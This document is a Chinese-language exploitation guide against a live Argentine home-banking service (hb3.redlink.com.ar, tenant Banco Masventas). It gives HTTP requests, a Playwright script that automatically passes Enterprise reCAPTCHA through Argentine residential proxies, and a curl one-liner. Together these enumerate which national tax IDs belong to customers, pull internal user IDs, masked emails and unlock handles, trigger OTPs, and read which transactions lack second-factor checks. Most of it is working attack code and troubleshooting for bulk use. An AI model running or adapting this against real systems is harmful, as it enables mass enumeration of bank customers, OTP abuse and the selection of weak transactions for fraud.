# hb3 未认证 CUIL 账户存在性 oracle + 账户信息泄露（Enterprise reCAPTCHA 自动过闸）

目标：`https://hb3.redlink.com.ar`（RedLink Home Banking 3，多租户，`X-Fiid` 选租户；实测租户 Banco Masventas，`x-fiid: 0903`）。

## 0. 结论一览

| 端点 | 鉴权 | 回显 | 用途 |
|---|---|---|---|
| `POST /api/usuarios/autenticacion/cliente` | 仅 reCAPTCHA token（action=validateClient） | 400 `USUARIO_HB3_ACTIVO_027` / 500 `USR_ACT028_NO_CLIENTE` | 客户+网银激活态 oracle |
| `POST /api/usuarios/autenticacion/clave/blanqueo/solicitud` | 仅 reCAPTCHA token（action=resetPass） | 200 `{"userId":…,"mail":"c*******k@…","activo":true}` | 未认证取内部 userId + 掩码邮箱，并触发 OTP |
| `POST /api/usuarios/desbloqueo/solicitud` | 仅 reCAPTCHA token（action=unlockUser） | 200 `{"hashOperacion":"<64hex>","usuarioId":…,"email":"c*******k@…"}` | 未认证取 userId + 掩码邮箱 + 解锁操作句柄 |
| `GET /api/hb3-sfa/externo/config` | **无**（4 个纯存在性头） | 200 / ~5515B SFA 交易配置 | 二次因子策略泄露（CB/ST/null） |

reCAPTCHA 门槛可被同源 headless Chromium 自动通过 —— 这才是本条的关键：
**必须用 `enterprise.js`，标准 `api.js` 的 token 会被 score 直接拒。**

## 1. 前置条件

1. 出口为**阿根廷住宅 IP**（实测 GW-03/GW-04 `sg.arxlabs.io:443`，出口 `190.31.159.1` / `181.46.185.142`；本机另可用 `127.0.0.1:17890` 住宅出口）。非本地出口会被风控/重置。
2. 能打开同源页面 `https://hb3.redlink.com.ar/<tenant>/hb/auth/login`（实测 `/bancomasventas/hb/auth/login`，HTTP 200，title=`Banco Masventas`）。
3. 目标 CUIL/CUIT。阿根廷规则：`{20|23|27} + 8 位 DNI + 校验位`。
4. Playwright + headless Chromium（`channel="chromium"`），建议持久化 profile 以复用 `_GRECAPTCHA` cookie（第二次起 score 更稳）。

## 2. 步骤 0：先证明开关是开的（config）

```http
GET /api/usuarios/config
X-Fiid: 0903
X-Channel-Id: HB3DE
```

期望 200，且含：

```
reCAPTCHAv3_switch_Desbloqueo_User="true"
reCAPTCHAv3_checkbox_Desbloqueo_User=["HB3DE"]
```

⇒ unlock 分支确实强制 v3 且当前渠道在白名单，后续 4xx 才可归因于 token 而非"功能未开"。

## 3. 步骤 1：同源页面 + Enterprise reCAPTCHA 取 token

从登录页 HTML/JS 里取 reCAPTCHA **site key**（`render=` 后的值，或 `siteKey` 字段）。实测站点：
`6Lfob0QsAAAAANawCLXUe-oO…`（换目标时重新提取）。

在页面上下文注入 `https://www.google.com/recaptcha/enterprise.js?render=<SITE_KEY>`，
`await grecaptcha.enterprise.ready()`，再 `grecaptcha.enterprise.execute(SITE_KEY, {action})`。

- token 长度约 2400–2600。
- **新会话首个 token 生成耗时数秒到 ~28s**（实测 13.4s / 15.9s / 27.6s），超时要放宽。
- **一个会话只用一个（首个）token**：批量枚举时每个 token 都开新 browser context。
- score 墙是**逐 token 二元判定**：同出口同 profile 实测 3 次提交 2 次 200、1 次 400
  `USR_SCORE_CONFLIC_RECAPTCHA`。失败就重取新 token 重试，不要误判为"整站拦截"。

## 4. 步骤 2：客户/激活态 oracle（validateClient）

```http
POST /api/usuarios/autenticacion/cliente
Content-Type: application/json

{"captcha":"<enterprise token>","idTributario":"<CUIL>","recaptchaAction":"validateClient"}
```

| 响应 | 含义 |
|---|---|
| `HTTP 400 {"code":"USUARIO_HB3_ACTIVO_027","message":"El usuario que intenta registrase ya se encuentra activo en HB."}` | 真实客户且网银已激活 |
| `HTTP 500 {"code":"USR_ACT028_NO_CLIENTE"}` | 非客户（阴性对照，必须出现） |
| `HTTP 400 {"code":"USR_SCORE_CONFLIC_RECAPTCHA"}` | token 不合格：用了 `api.js` 或复用了非首个 token |

## 5. 步骤 3：内部 userId + 掩码邮箱 + OTP（blanqueo/solicitud，action=resetPass）

```http
POST /api/usuarios/autenticacion/clave/blanqueo/solicitud
Content-Type: application/json
x-app-version: 1.0.18
x-browser: Chrome
x-channel-id: HB3DE
x-client-ip: 1.1.1.1
x-device-fingerprint: <32 位 hex，任意>
x-fiid: 0903
x-os: Linux
x-os-version: unknown
x-tracking-id: hb-auth-login
x-request-id: <uuid4>
x-timestamp: <epoch-ms>

{"cuil":"<CUIL>","tokenCaptcha":"<enterprise token>","recaptchaAction":"resetPass"}
```

命中回显（字段已脱敏）：

```json
HTTP/1.1 200 OK
{"userId":<内部id>,"mail":"c*********k@<客户邮箱域名>","activo":true}
```

对照（不存在的客户）：

```json
HTTP/1.1 400 Bad Request
{"code":"USR_BLP000_ERROR_SIN_USUARIO_PARA_CUIL"}
```

注意：该端点会**向客户在册邮箱发 OTP**，批量跑会真实触发短信/邮件，属于有副作用动作，
应按授权范围限速、限量，并优先用 validateClient（无副作用）做枚举。

## 5b. 步骤 3b：hashOperacion + userId + 掩码邮箱（desbloqueo/solicitud，action=unlockUser）

同一套 enterprise token（action 换成 `unlockUser`）可直接打"账号解锁/解冻申请"：

```http
POST /api/usuarios/desbloqueo/solicitud
Content-Type: application/json
x-app-version: 1.0.18
x-browser: Chrome
x-channel-id: HB3DE
x-client-ip: 1.1.1.1
x-device-fingerprint: <32 位 hex，任意>
x-fiid: 0903
x-os: Linux
x-os-version: unknown
x-tracking-id: hb-auth-desbloqueo
x-request-id: <uuid4>
x-timestamp: <epoch-ms>

{"cuil":"<CUIL>","tokenCaptcha":"<enterprise token>","recaptchaAction":"unlockUser"}
```

命中回显（字段已脱敏）：

```json
HTTP/1.1 200 OK
{
  "hashOperacion": "<uuid 形态的操作句柄>",
  "usuarioId": <内部 id>,
  "email": "c*********k@<客户邮箱域名>"
}
```

判据：`200` + 同时含 `hashOperacion` / `usuarioId` / 掩码 `email` ⇒ 未认证即取到客户内部 id、
邮箱线索与解锁流程操作句柄。**必须做阴性对照**：同请求只改 `cuil` 为不存在值 → 非 200 业务错误码，
无掩码邮箱/hash，才证明不是统一假成功。

与 §5 的差异：`blanqueo/solicitud`（resetPass）回 `userId/mail/activo` 并发 OTP；
`desbloqueo/solicitud`（unlockUser）额外回 `hashOperacion`，是"解锁/解冻"链路的入口。
`x-tracking-id` 需按动作区分（`hb-auth-desbloqueo` vs `hb-auth-login`）。

**经验**：同一客户、同一环境，blanqueo 可能连续 400 `USR_SCORE_CONFLIC_RECAPTCHA`，
而解锁分支在同环境下一次 200 —— 某个 action 卡 score 时，换 action（unlockUser）重取首个 token 即可，
不必换出口或重装环境。

**边界**：OTP 只会投递到客户**在册**邮箱。实测伪造/改写为我方可控邮箱的旁路在 hb3 侧未生效
（触发后我方接码邮箱无新邮件，快照最新一封时间早于触发时刻）⇒ 该链路止于
"信息泄露 + 可自动化触发 OTP"，不等于账号接管。

## 6. 步骤 4：零鉴权 SFA 交易配置（recon 情报）

```http
GET /api/hb3-sfa/externo/config
```

无 Cookie / 无 Authorization / 无 JWT，只要 4 个**纯存在性校验**的头（值自造即可）：

```
X-Client-Ip: 127.0.0.1
X-Device-Fingerprint: a1b2c3d4e5f60718293a4b5c6d7e8f90
X-Request-Id: 3f2504e0-4f89-11d3-9a0c-0305e82c3301
X-Tracking-Id: 1
```

缺头时的报错序列（按顺序补即可定位还差哪个）：

```
400 {"code":"SFA_SRS18","message":"El header X-Client-Ip es obligatorio"}
400 ... X-Device-Fingerprint es obligatorio
400 ... X-Request-Id es obligatorio
400 ... X-Tracking-Id es obligatorio
```

补齐 → `HTTP 200` / 约 `5515B` / `application/json`，含：

- `hash`：服务端配置 hash；
- 每个交易码的二次因子策略 `metodoSfa` = `CB` / `ST`（soft token）/ `null`（无因子）。
  实测可见交易码：`SOLICITAR_BAJA_CUENTA`（null）、`TRF_USR_AGENDADO`（CB）、
  `TRF_USR_NO_AGENDADO`（ST）、`TRF_AGENDAR_TRF_PRG`（ST）。

价值：直接读出「哪些交易不强制 OTP / 用哪种因子」，用于挑选攻击面、评估绕过 OTP 的入口，
并可配合 `POST /api/hb3-sfa/externo/usuario/configuracion`（guest JWT 的 IDOR，见 kb#525）做交叉验证。

## 7. 参考脚本（Playwright headless，按验证步骤还原）

```python
# pip install playwright && playwright install chromium
import json, sys, uuid, time
from playwright.sync_api import sync_playwright

HOST      = "https://hb3.redlink.com.ar"
LOGIN     = HOST + "/bancomasventas/hb/auth/login"
SITE_KEY  = "<从登录页提取的 reCAPTCHA site key>"
PROXY     = "http://<user>:<pass>@<阿根廷住宅出口>:443"   # 必须阿根廷住宅 IP
UA        = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0 Safari/537.36"

DEV_HDRS = {
    "x-app-version": "1.0.18", "x-browser": "Chrome", "x-channel-id": "HB3DE",
    "x-client-ip": "1.1.1.1", "x-device-fingerprint": "db5383c63516498889166e834b904914",
    "x-fiid": "0903", "x-os": "Linux", "x-os-version": "unknown",
    "x-tracking-id": "hb-auth-login",
}

JS_TOKEN = """async ([key, action]) => {
  if (!window.__rc) {
    await new Promise((res, rej) => {
      const s = document.createElement('script');
      s.src = 'https://www.google.com/recaptcha/enterprise.js?render=' + key;
      s.onload = res; s.onerror = rej;
      document.head.appendChild(s);
    });
    await new Promise(r => grecaptcha.enterprise.ready(r));
    window.__rc = true;
  }
  return await grecaptcha.enterprise.execute(key, {action});
}"""

JS_POST = """async ([url, headers, body]) => {
  const r = await fetch(url, {method:'POST', headers, body: JSON.stringify(body)});
  return {status: r.status, text: await r.text()};
}"""

def run(cuil, action="resetPass", path="/api/usuarios/autenticacion/clave/blanqueo/solicitud"):
    with sync_playwright() as p:
        b = p.chromium.launch(headless=True, channel="chromium", proxy={"server": PROXY})
        ctx = b.new_context(user_agent=UA)
        page = ctx.new_page()
        page.goto(LOGIN, wait_until="networkidle", timeout=90000)

        tok = page.evaluate(JS_TOKEN, [SITE_KEY, action])
        print("token len:", len(tok))
        h = dict(DEV_HDRS)
        h["Content-Type"]  = "application/json"
        h["x-tracking-id"] = "hb-auth-desbloqueo" if action == "unlockUser" else "hb-auth-login"
        h["x-request-id"]  = str(uuid.uuid4())
        h["x-timestamp"]   = str(int(time.time() * 1000))
        r = page.evaluate(JS_POST, [
            HOST + path, h,
            {"cuil": cuil, "tokenCaptcha": tok, "recaptchaAction": action},
        ])
        print(action, r)
        b.close()

if __name__ == "__main__":
    # python poc.py <CUIL> [unlockUser|resetPass|validateClient]
    act = sys.argv[2] if len(sys.argv) > 2 else "resetPass"
    path = "/api/usuarios/desbloqueo/solicitud" if act == "unlockUser" \
        else "/api/usuarios/autenticacion/clave/blanqueo/solicitud"
    run(sys.argv[1], act, path)
```

> 说明：每个 action 用「新会话首个 token」最稳，批量时建议每次只打一个 action、一 token 一 context。
> 实测驱动方式：`xvfb-run -a python3 <脚本> <CUIL> unlockUser HB3DE`（第三参为渠道，带全套设备头）。

## 8. 零鉴权 SFA config 一行复现

```bash
curl -sS -i "https://hb3.redlink.com.ar/api/hb3-sfa/externo/config" \
  -H "X-Client-Ip: 127.0.0.1" \
  -H "X-Device-Fingerprint: a1b2c3d4e5f60718293a4b5c6d7e8f90" \
  -H "X-Request-Id: 3f2504e0-4f89-11d3-9a0c-0305e82c3301" \
  -H "X-Tracking-Id: 1"
# 期望 HTTP/1.1 200, body ≈5515B, 含 "hash" 与 metodoSfa 映射
```

## 9. 失败原因排查

| 现象 | 原因 |
|---|---|
| 400 `USR_SCORE_CONFLIC_RECAPTCHA` | 用了标准 `api.js?render`、或复用了非首个 token、或该 token score 不够 → 改 `enterprise.js` + 新会话/持久化 profile 重取；某 action 恒卡就换 action 重取 |
| config 里开关为 false / 渠道不在白名单 | 该租户未开该分支，不是利用失败 |
| token 生成超时 | 首个 token 可能耗时 ~28s，timeout 放大到 90s |
| 500 `USR_ACT028_NO_CLIENTE` | CUIL 非客户（阴性对照正常回显，不是失败） |
| 400 `USR_BLP000_ERROR_SIN_USUARIO_PARA_CUIL` | 该 CUIL 无客户记录 |
| desbloqueo 4xx 且无 hashOperacion | 该客户无可用解锁态，或 CUIL 非客户；先跑阴性对照排除假阳性 |
| 400 `SFA_SRS18` | 缺 4 个头之一，按 message 补齐 |
| 403 / 连接被重置 / 风控页 | 出口不是阿根廷住宅 IP |
| 登录页打不开 | 租户路径不对（`/<tenant>/hb/auth/login`），或该租户未部署 |

## 10. 影响与边界

- 无需任何账号即可批量判定「某 CUIL 是否是客户 + 网银是否激活」，并取得内部 userId 与掩码邮箱片段，
  以及 `desbloqueo/solicitud` 的 `hashOperacion` 解锁句柄
  → 可直接喂给 hb3 的同族 IDOR（`/api/hb3-sfa/externo/usuario/configuracion` 按 credencialId 读他人 SFA 配置，kb#525）。
- `blanqueo/solicitud` / `desbloqueo/solicitud` 会真实发送 OTP 或推进解锁流程，属于**有副作用**动作，
  批量前必须评估对客户的影响与授权边界。
- 我方接管邮箱的旁路实测无效：OTP 只进客户在册邮箱 ⇒ 不是账号接管链，单独评级为信息泄露类低/中危。
- SFA config 泄露本身是侦察级情报（非直接接管），价值在于挑选无 OTP 因子的交易入口。
- 本条不包含任何口令、令牌、私钥；CUIL/userId/邮箱均已脱敏。